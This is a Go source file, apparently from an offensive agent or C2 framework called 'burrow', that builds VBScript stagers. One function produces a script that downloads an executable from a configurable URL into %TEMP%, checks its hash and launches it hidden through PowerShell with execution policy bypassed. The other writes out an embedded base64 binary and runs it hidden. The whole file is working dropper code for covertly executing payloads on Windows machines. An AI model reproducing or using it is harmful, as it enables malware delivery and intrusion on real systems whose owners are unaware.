package payload

import (
	"strings"
)

func generateVBS(cfg Config) ([]byte, error) {
	if cfg.Embed != "" {
		return generateVBSEmbedded(cfg)
	}
	args := buildAgentArgs(cfg)
	dl := cfg.Download
	template := `On Error Resume Next
Set objShell = CreateObject("WScript.Shell")
Set objFSO = CreateObject("Scripting.FileSystemObject")
tmp = objShell.ExpandEnvironmentStrings("%%TEMP%%")
exePath = tmp & "\burrow_stager.exe"
Set objHTTP = CreateObject("MSXML2.XMLHTTP")
objHTTP.Open "GET", "DL_URL", False
objHTTP.Send
If objHTTP.Status = 200 Then
  Set objStream = CreateObject("ADODB.Stream")
  objStream.Open
  objStream.Type = 1
  objStream.Write objHTTP.ResponseBody
  objStream.SaveToFile exePath, 2
  objStream.Close
  verifyCmd = "powershell -ExecutionPolicy Bypass -NoProfile -NonInteractive -WindowStyle Hidden -Command ""$p=$env:TEMP+'\burrow_stager.exe';if (-not [String]::Equals((Get-FileHash -Algorithm SHA256 -LiteralPath $p).Hash,'DL_SHA256',[System.StringComparison]::OrdinalIgnoreCase)){Remove-Item -LiteralPath $p -Force;exit 1};Start-Process $p -ArgumentList '-c','AGENT_ARGS' -WindowStyle Hidden"""
  objShell.Run verifyCmd, 0, False
End If
`
	out := strings.ReplaceAll(template, "DL_URL", dl)
	out = strings.ReplaceAll(out, "DL_SHA256", cfg.DownloadSHA256)
	out = strings.ReplaceAll(out, "AGENT_ARGS", args)
	return []byte(out), nil
}

func generateVBSEmbedded(cfg Config) ([]byte, error) {
	b64, err := loadEmbeddedBinary(cfg.Embed)
	if err != nil {
		return nil, err
	}
	args := buildAgentArgs(cfg)
	template := `On Error Resume Next
Set objShell = CreateObject("WScript.Shell")
Set objFSO = CreateObject("Scripting.FileSystemObject")
tmp = objShell.ExpandEnvironmentStrings("%%TEMP%%")
exePath = tmp & "\burrow_stager.exe"
Set objXML = CreateObject("MSXML2.DOMDocument")
Set objNode = objXML.createElement("b64")
objNode.DataType = "bin.base64"
objNode.Text = "B64_PLACEHOLDER"
Set objStream = CreateObject("ADODB.Stream")
objStream.Open
objStream.Type = 1
objStream.Write objNode.NodeTypedValue
objStream.SaveToFile exePath, 2
objStream.Close
objShell.Run """" & exePath & """" & " -c AGENT_ARGS_EMBED", 0, False
`
	out := strings.ReplaceAll(template, "B64_PLACEHOLDER", b64)
	out = strings.ReplaceAll(out, "AGENT_ARGS_EMBED", args)
	return []byte(out), nil
}
